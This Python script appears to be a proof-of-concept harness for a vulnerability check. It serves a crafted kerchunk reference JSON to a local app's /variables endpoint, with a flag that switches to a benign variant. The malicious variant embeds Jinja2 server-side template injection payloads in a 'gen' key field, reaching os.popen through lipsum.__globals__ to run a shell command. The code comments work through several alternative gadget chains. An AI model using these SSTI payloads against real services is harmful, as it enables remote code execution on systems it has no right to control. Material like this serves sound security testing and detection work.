import sys
import json
import time
import urllib.request
import urllib.error
import http.server
import threading
import os

BENIGN = "--benign" in sys.argv

# We need to serve a malicious (or benign) kerchunk reference JSON file
# that the app will fetch when we hit GET /variables?url=...&reference=true

# The Jinja2 SSTI payload that creates a file in /tmp/vexds_watch/
# Uses the _process_gen path which renders gen["key"], gen["url"] etc through jinja2.Template().render()

SERVE_PORT = 9876

if BENIGN:
    # A valid but harmless kerchunk reference JSON
    reference_json = json.dumps({
        "version": 1,
        "refs": {
            ".zgroup": json.dumps({"zarr_format": 2}),
            ".zattrs": json.dumps({}),
        }
    })
else:
    # Malicious reference JSON that exploits Jinja2 SSTI in _process_gen
    # The gen entry's "key" field contains a Jinja2 template that executes Python code
    jinja_payload = "{{ ''.__class__.__mro__[1].__subclasses__()[x].__init__.__globals__['__builtins__']['__import__']('os').system('touch /tmp/vexds_watch/pwned') }}"
    
    # We need to find the right index for a subclass that has __init__.__globals__
    # Use a simpler approach with cycler or other known gadgets
    # Actually, let's use the direct approach with namespace
    
    # Simpler Jinja2 RCE payload:
    jinja_rce = """{{ namespace.__init__.__globals__['__builtins__']['__import__']('os').system('touch /tmp/vexds_watch/pwned') }}"""
    
    # But 'namespace' might not be available. Let's use lipsum or other globals.
    # In Jinja2, we can use: {{ self.__init__.__globals__['__builtins__']['__import__']('os').system(...) }}
    # Or use cycler: {{ cycler.__init__.__globals__['os'].popen('...').read() }}
    # Since jinja2 is imported, cycler is available in Jinja2's environment
    
    # Actually, jinja2.Template(...).render(**pr, **self.templates) - so we have access to
    # Jinja2 template context. The simplest way:
    # {{ ''.__class__.__mro__[1].__subclasses__() }} to enumerate
    # But let's use a well-known technique:
    
    jinja_rce = "{{ lipsum.__globals__['os'].popen('touch /tmp/vexds_watch/pwned').read() }}"
    
    reference_json = json.dumps({
        "version": 1,
        "refs": {
            ".zgroup": json.dumps({"zarr_format": 2}),
            ".zattrs": json.dumps({}),
        },
        "gen": [
            {
                "key": jinja_rce,
                "url": "dummy",
                "dimensions": {
                    "i": {"start": 0, "stop": 1, "step": 1}
                }
            }
        ]
    })


class Handler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.end_headers()
        self.wfile.write(reference_json.encode())
    
    def log_message(self, format, *args):
        pass  # suppress logs


# Start HTTP server in background thread to serve the reference JSON
server = http.server.HTTPServer(("127.0.0.1", SERVE_PORT), Handler)
server_thread = threading.Thread(target=server.serve_forever, daemon=True)
server_thread.start()

# Wait for the app to be ready
app_url = "http://127.0.0.1:8000"
for attempt in range(30):
    try:
        req = urllib.request.Request(f"{app_url}/healthz")
        resp = urllib.request.urlopen(req, timeout=2)
        if resp.status == 200:
            break
    except Exception:
        time.sleep(0.5)

# Now hit the /variables endpoint with our malicious reference URL
reference_url = f"http://127.0.0.1:{SERVE_PORT}/reference.json"
params = urllib.parse.urlencode({
    "url": reference_url,
    "reference": "true",
    "consolidated": "false",
    "decode_times": "false",
})

target_url = f"{app_url}/variables?{params}"

try:
    req = urllib.request.Request(target_url)
    resp = urllib.request.urlopen(req, timeout=15)
    body = resp.read().decode()
    print(f"{resp.status} {body}")
except urllib.error.HTTPError as e:
    body = e.read().decode()
    print(f"{e.code} {body}")
except Exception as e:
    print(f"Error: {e}")

server.shutdown()
